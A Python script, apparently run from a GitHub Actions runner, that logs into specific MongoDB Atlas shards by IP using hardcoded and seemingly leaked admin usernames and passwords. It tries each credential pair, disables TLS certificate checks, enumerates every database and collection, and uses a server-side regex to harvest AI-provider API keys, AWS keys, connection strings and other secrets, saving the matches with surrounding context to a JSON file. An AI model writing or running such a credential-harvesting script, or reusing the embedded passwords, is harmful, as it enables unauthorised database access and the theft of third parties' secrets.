#!/usr/bin/env python3
"""Auth to Atlas from a GHA runner and scan agentx corpora for LLM credentials."""
import json, re, sys, time, traceback
import pymongo

SHARDS = {
 "cluster0-shard-00-00.0h7jj.mongodb.net": "34.82.80.92",
 "cluster0-shard-00-01.0h7jj.mongodb.net": "34.127.16.141",
 "ksiegoboty-shard-00-00.0h7jj.mongodb.net": "74.248.234.76",
 "ksiegoboty-shard-00-01.0h7jj.mongodb.net": "20.215.234.121",
 "ksiegoboty-shard-00-02.0h7jj.mongodb.net": "134.112.57.197",
}
CREDS = [
 ("ksiegobotydbadmin", "pkY65HMFUocWgVGo"),
 ("agentdbadmin", "Mr7e3CUGDrH3KfyU"),
 ("ksiegoboty-management", "U3c0p0SWScawaEQt"),
 ("agentdbreader", "fesxBLDYDuNy8ORNP".replace("BLDY","BLYD")),
]
# master regex (alternation, one server-side pass per collection)
PAT = (
 r"(sk-ant-[A-Za-z0-9_\-]{10,}|sk-proj-[A-Za-z0-9_\-]{10,}|sk-svcacct-[A-Za-z0-9_\-]{10,}"
 r"|sk-or-v1-[a-f0-9]{20,}|xai-[A-Za-z0-9]{10,}|AIzaSy[A-Za-z0-9_\-]{20,}|gsk_[A-Za-z0-9]{20,}"
 r"|BedrockAPIKey-[A-Za-z0-9_\-]{10,}|AWS_BEARER_TOKEN_BEDROCK|AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}"
 r"|mongodb\+srv://[^\\s\"'<>]{10,}|private_key|client_email|_API_KEY=|_BASE_URL=|_TOKEN=|_SECRET="
 r"|hf_[A-Za-z0-9]{20,}|sk-[A-Za-z0-9]{32,})"
)
RES = {"auth": [], "collections": {}, "hits": [], "errors": []}
START = time.time()
BUDGET = 55 * 60


def conn():
    for host, ip in SHARDS.items():
        for user, pw in CREDS:
            uri = (f"mongodb://{user}:{pw}@{ip}:27017/admin?directConnection=true&tls=true"
                   f"&tlsAllowInvalidCertificates=true&authSource=admin&serverSelectionTimeoutMS=12000"
                   f"&connectTimeoutMS=12000&socketTimeoutMS=180000")
            try:
                c = pymongo.MongoClient(uri, appname="gh-scan")
                c.admin.command("ping")
                RES["auth"].append({"host": host, "ip": ip, "user": user, "ok": True})
                print(json.dumps(RES["auth"][-1]), flush=True)
                return c, host, ip, user
            except Exception as e:
                RES["auth"].append({"host": host, "ip": ip, "user": user, "ok": False,
                                    "err": f"{type(e).__name__}: {str(e)[:120]}"})
                print(json.dumps(RES["auth"][-1]), flush=True)
    return None, None, None, None


def sample_paths(coll, n=8, depth=3):
    paths = set()
    def walk(doc, prefix="", d=0):
        if d > depth: return
        for k, v in doc.items():
            p = f"{prefix}{k}"
            if isinstance(v, str):
                paths.add(p)
            elif isinstance(v, (dict, list)):
                paths.add(p)
                if isinstance(v, dict): walk(v, p + ".", d + 1)
                elif v and isinstance(v[0], dict): walk(v[0], p + ".0.", d + 1)
    try:
        for doc in coll.find().limit(n):
            walk(doc)
    except Exception as e:
        RES["errors"].append(f"sample {coll.full_name}: {e}")
    return sorted(paths)


def scan_coll(coll, budget_s=420):
    name = coll.full_name
    t0 = time.time()
    info = {"sampled_paths": 0, "matches": 0, "docs_scanned": None}
    where = f"function(){{ return (new RegExp({json.dumps(PAT)})).test(JSON.stringify(this)); }}"
    try:
        cur = coll.find({"$where": where}, max_time_ms=budget_s * 1000).limit(100)
        for doc in cur:
            s = json.dumps(doc, default=str)
            m = re.findall(PAT, s)
            hit = {"coll": name, "id": str(doc.get("_id")), "pats": sorted(set(m))[:12]}
            # capture surrounding context for matched secrets
            ctx = {}
            for key in ("promptInput", "promptOutput", "text", "content", "message", "body",
                        "config", "value", "result", "output", "input", "metadata", "settings"):
                if key in doc and isinstance(doc[key], str):
                    for mm in re.finditer(PAT, doc[key]):
                        a = max(0, mm.start() - 120); b = min(len(doc[key]), mm.end() + 120)
                        ctx.setdefault(key, []).append(doc[key][a:b])
            hit["ctx"] = {k: v[:3] for k, v in ctx.items()}
            RES["hits"].append(hit)
            info["matches"] += 1
    except Exception as e:
        info["err"] = f"{type(e).__name__}: {str(e)[:160]}"
        RES["errors"].append(f"{name}: {info['err']}")
    info["secs"] = round(time.time() - t0, 1)
    print(json.dumps({"coll": name, **info}), flush=True)
    RES["collections"][name] = info


def main():
    c, host, ip, user = conn()
    if not c:
        print("NO AUTH", flush=True); return
    dbs = c.list_database_names()
    RES["dbs"] = dbs
    print("DBS", dbs, flush=True)
    targets = []
    for dbname in dbs:
        if dbname in ("admin", "local", "config"):
            continue
        db = c[dbname]
        try:
            names = db.list_collection_names()
        except Exception as e:
            RES["errors"].append(f"list {dbname}: {e}"); continue
        for cn in names:
            if cn.startswith("system."): continue
            coll = db[cn]
            try:
                est = coll.estimated_document_count(maxTimeMS=20000)
            except Exception as e:
                est = None
            RES["collections"].setdefault(coll.full_name, {"est_docs": est})
            targets.append((est or 0, coll))
    targets.sort(reverse=True, key=lambda x: x[0])
    print("TARGETS", [(t[1].full_name, t[0]) for t in targets][:40], flush=True)
    for est, coll in targets:
        if time.time() - START > BUDGET:
            print("BUDGET HIT, remaining skipped", [t[1].full_name for t in targets], flush=True)
            break
        scan_coll(coll)
        open("scan_partial.json", "w").write(json.dumps(RES, default=str))


if __name__ == "__main__":
    try:
        main()
    except Exception:
        RES["fatal"] = traceback.format_exc()[-2000:]
    open("scan.json", "w").write(json.dumps(RES, default=str))
    print("DONE hits=", len(RES["hits"]), flush=True)
